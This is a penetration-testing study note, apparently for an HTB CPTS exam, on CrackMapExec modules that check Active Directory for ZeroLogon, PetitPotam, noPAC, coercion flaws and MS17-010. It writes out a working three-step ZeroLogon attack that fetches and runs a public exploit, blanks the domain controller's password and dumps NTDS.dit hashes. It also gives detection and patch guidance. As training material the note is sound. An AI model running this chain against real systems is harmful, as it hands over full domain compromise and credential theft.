`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - crackmapexec
  - vulnerability-scanning
date: "2026-09-07"
status: complete
difficulty: intermediate
---

# CrackMapExec: Vulnerability Scanning Modules

> **🎯 Objective:** Identify and exploit critical Active Directory vulnerabilities using CrackMapExec (CME) vulnerability modules.

---

## 📋 Overview

CrackMapExec includes built-in modules to scan for well-known Active Directory vulnerabilities. 

**Crucial Rule:** CME vulnerability modules are primarily **checkers**, not **exploiters**. They safely test the target, report if it is `VULNERABLE`, and provide a GitHub link to the actual Proof of Concept (PoC) script needed to execute the attack.

---

## 💥 Phase 1: The Vulnerability Matrix

| Vulnerability | CME Module | Auth Required? | What it does (Simplified) |
|---|---|---|---|
| **ZeroLogon** (CVE-2020-1472) | `-M zerologon` | **No** | Flaw in Netlogon. Allows resetting the Domain Controller (DC) machine account password to blank. |
| **PetitPotam** | `-M petitpotam` | No / Low | Triggers the DC to authenticate to an attacker-controlled machine via NTLM (used for NTLM Relaying). |
| **noPAC** (SamAccountName Spoofing) | `-M nopac` | **Yes** | Abuses Kerberos PAC validation. Spoofing a user name (e.g., `Administrator `) can grant Domain Admin tickets. |
| **DFSCoerce** | `-M dfscoerce` | **Yes** | Abuses the Distributed File System (DFS) protocol to force the DC to send its NTLM hash to an attacker. |
| **ShadowCoerce** | `-M shadowcoerce` | **Yes** | Abuses the Volume Shadow Copy Service (VSS) to force an NTLM authentication relay. |
| **MS17-010** (EternalBlue) | `-M ms17-010` | **No** | Critical unauthenticated Remote Code Execution (RCE) flaw in legacy SMBv1. |

---

## 🔍 Phase 2: Execution & The `--verbose` Trick

When running these modules through a pivot (e.g., using `proxychains4`), the syntax is straightforward:

```bash
# Standard Vulnerability Check
proxychains4 -q crackmapexec smb <DC_IP> -u <user> -p '<password>' -M <module_name>
```

> [!WARNING] The Silent Failure Trap
> Many CME modules (like `shadowcoerce` or `dfscoerce`) are completely **silent** if the target is *not* vulnerable. You will see no "VULNERABLE" or "NOT VULNERABLE" message. 
> 
> **The Fix:** Add the `--verbose` flag *before* the protocol to force CME to print debug logs:
> ```bash
> proxychains4 -q crackmapexec --verbose smb <DC_IP> -u <user> -p '<pass>' -M shadowcoerce
> ```
> *Look for debug lines stating: `Target not vulnerable to ShadowCoerce`.*

---

## ⚔️ Phase 3: Exploitation Flow (ZeroLogon Example)

Once CME confirms a vulnerability, you transition to a dedicated external tool. Here is the standard 3-step flow for ZeroLogon:

### Step 1: Confirm Vulnerability
```bash
proxychains4 -q crackmapexec smb 172.16.10.3 -M zerologon
# Output: VULNERABLE
```

### Step 2: Execute External PoC
Download and run the exploit script (e.g., dirkjanm's ZeroLogon exploit) through the proxy. This resets the DC's machine account password to an empty string.
```bash
git clone https://github.com/dirkjanm/CVE-2020-1472 -q
cd CVE-2020-1472/
proxychains4 -q python3 cve-2020-1472-exploit.py dc01 172.16.10.3
# Output: Target vulnerable, changing account password to empty string
```

### Step 3: Dump Credentials as the Machine Account
Authenticate as the Domain Controller's machine account (denoted by the `$`) using the newly blank password, and dump the NTDS.dit database.
```bash
proxychains4 -q crackmapexec smb 172.16.10.3 -u 'DC01$' -p '' --ntds
```

---

## 🗺️ Exam Mental Model

```text
Identify Target -> Run CME Checker Module (-M) -> Read Output (VULNERABLE?) -> Fetch External PoC -> Exploit -> Post-Exploitation (Dump NTDS / Relaying)
```

> [!SUCCESS] Vulnerability Scanning Rule of Thumb
> CME tells you *if* the door is unlocked (Checker). You must use a dedicated script to actually *walk through* it (Exploiter). 

---

## 🛡️ Defensive Perspective

| Vulnerability | Detection | Mitigation |
|---|---|---|
| **ZeroLogon** | Monitor Event ID 4742 (Password changes on machine accounts) | Apply MSKB4571729 patch. Enforce secure RPC. |
| **NTLM Relaying** (PetitPotam/Coerce) | Monitor for abnormal NTLM authentications (Event ID 4776) | Disable NTLM where possible. Enforce SMB/LDAP Signing & EPA. |
| **noPAC** | Monitor for abnormal S4U2Self requests and PAC validation failures | Apply MSKB5007247 patch. |
| **MS17-010** | IDS/IPS signatures, SMBv1 traffic alerts | Disable SMBv1 entirely. Apply MS17-010 patches. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **CME Modules are Checkers:** They verify vulnerabilities but rarely execute the full exploit.
> 2. **Use `--verbose`:** Essential for troubleshooting silent modules like ShadowCoerce or DFSCoerce.
> 3. **Machine Accounts (`$`):** After ZeroLogon, you authenticate as the DC itself (`DC01$`) with a blank password (`-p ''`) to dump NTDS.
> 4. **State Corruption:** Exploits like ZeroLogon break the domain's secure channel. You **must reset the HTB machine** to test other vulnerabilities afterward, as the machine's state is permanently altered.

---

## 🔗 Related Topics

- [[Active Directory Exploitation]]
- [[NTLM Relaying Attacks]]
- [[Kerberos Ticket Forging]]
- [[Proxychains & Pivoting]]

---

## 🧪 Practice

- [ ] Run `crackmapexec smb <IP> -M zerologon` and observe the output.
- [ ] Practice the `--verbose` flag on a module like `shadowcoerce` to see the debug output.
- [ ] Simulate the 3-step ZeroLogon flow in a controlled HTB lab environment.
```